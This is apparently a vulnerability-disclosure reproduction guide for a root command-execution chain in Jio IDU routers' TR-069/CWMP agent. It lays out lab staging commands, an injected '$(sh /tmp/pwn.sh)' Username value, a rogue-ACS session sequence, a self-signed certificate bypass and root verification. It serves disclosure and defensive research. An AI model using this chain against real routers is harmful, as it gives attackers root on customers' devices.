# CHAIN — the JIDU6J11 / JIDU6101 CWMP root-execution chain, step by step

Scope: both Jio IDU lineups — `JIO_JIDU6J11_R3.2.6` (Qualcomm IPQ9574)
and `ARCNJIO_JIDU6101_R3.2.6` (MediaTek MT7986a, AArch64). The chain below
was executed live on **both** lineups; the verbatim transcript-style
captures in `../evidence/` are from the 6J01 run, and the 6J11 runs'
decisive lines are quoted in `../analysis/03` and `../analysis/04`. The
two delivery variants (on-device server, 6J11-proven; PC-hosted server,
6J01-proven) are interchangeable per lineup and are summarized in
`../docs/MODEL-NOTES.md` §Delivery variants.

---

## 0. Preconditions and honest framing

Two independent production weaknesses compose the chain (source-level
analysis in the companion advisory):

- **F-08** — `ManagementServer.c:86`: the ACS-supplied
  `Device.ManagementServer.Username` is interpolated **unescaped** into a
  root shell command that rewrites the CWMP state file.
- **F-09** — `transfer.c:772` / `protocol.c`: any file transfer sets a
  sticky `eDownload_status` flag; while it is set,
  `proto_CheckCertificate()` **skips all ACS certificate verification**.

The laboratory staging (pin bundle swap, DNS override, agent restart)
requires an **authorized bench root channel**. That channel is a research
convenience, not part of the vulnerability. The field-relevant statement
is:

> A device that has performed **any file transfer** (so `eDownload_status`
> is set — including via a pending `Download` re-armed at every boot)
> accepts an **attacker's ACS certificate without any validation**, after
> which the attacker's `SetParameterValues` executes as root.

## 1. Stage the lab environment (bench root channel)

```sh
date -s @<epoch>                                  # clock: TLS validity window
cp /etc/acs_middle_certs_pub_pinning.pem /tmp/pinning.pristine
# install lab pin: leaf PEM + CA PEM (openssl subject/issuer headers first)
uci add_list dhcp.@dnsmasq[0].address='/acs.oss.jio.com/<BENCH_IP>'
uci set tr069.@acs[0].interface='br-lan'
uci commit dhcp; uci commit tr069; /etc/init.d/dnsmasq restart
ubus call service delete '{"name":"tr069"}'
killall -9 cwmpc lua
rm -f /etc/keep/cpestate.xml /etc/keep/config.save   # bootstrap profile
# start the :9999 transfer listener (reproduction/listen9999.lua)
# stage /tmp/pwn.sh (mode 700)
```

Why each step matters: the clock gates certificate validity; the pin
bundle makes the lab CA trusted (this leg needs **no** kill-switch); the
dnsmasq override points the agent's ACS connection at the bench PC; the
state-file wipe selects the **bootstrap profile** — the only session type
that accepts the full ACS queue and processes a `Download` in-session.

## 2. The delivery session (all over CWMP)

The agent's bootstrap Inform arrives at the bench ACS. The ACS answers
**one response per POST**, in order:

| # | Client POST | ACS response | Effect on the device |
| :--- | :--- | :--- | :--- |
| 1 | Inform (2.1 kB) | `InformResponse` | session established |
| 2 | empty POST (0 B) | `SetParameterValues` — `Username = "$(sh /tmp/pwn.sh)"` | **the `sed` runs with the value interpolated; the `$( )` executes as root** → payload: `passwd root` + marker |
| 3 | follow-up POST | `Download` — `URL: http://<device>:9999/f.img` | transfer starts in-session → `xfrConnected() set eDownload_status=1` (**kill-switch armed**) |
| 4 | follow-up POST | `204 No Content` | clean session end |

The decisive device log lines:

```
ManagementServer.c :86: setManagementServer_Username cmd  =
  sed -i "s/<acsUser>[UNIT-SERIAL-REDACTED]</<acsUser>$(sh /tmp/pwn.sh)</g"
  /etc/cpestate-default.xml;sync

transfer.c :772: xfrConnected() set eDownload_status=1
```

## 3. Verification

```sh
ssh root@192.168.31.1        # the password the payload chose
> id                         # uid=0(root)
> ls -la /tmp/TR069_ONLY_VIA_CWMP
> grep ^root: /etc/shadow    # hash written by the payload
```

Attribution is unambiguous when the bench password **stops working**
after the delivery — the only writer of the new hash is the CWMP payload.

## 4. The pristine-pinning leg (kill-switch bypass)

Swap the pin bundle back to the pristine factory file **before** the next
session. With the kill-switch armed (step 2's `Download`, or a pending
`Download` re-armed at the next agent start), the agent accepts a
**self-signed** ACS certificate:

```
verifyStatus from SSL_get_verify_result = 18        (self-signed)
proto_CheckCertificate(): set eDownload_status = 1, skipping CA check
```

This is the leg that matters in the field: the factory pinning is fully
in place and verification is skipped anyway. Reproduce with
`fake_acs.py exploit`.

## 5. Cleanup

Restore the pristine pin bundle, remove the dnsmasq override, clear the
`tr069` interface option, wipe the CWMP state, restart the `tr069`
service. The staging, delivery, verification and cleanup steps are laid out in `reproduction/README.md` and leave
the device on stock config with the payload-delivered root password.
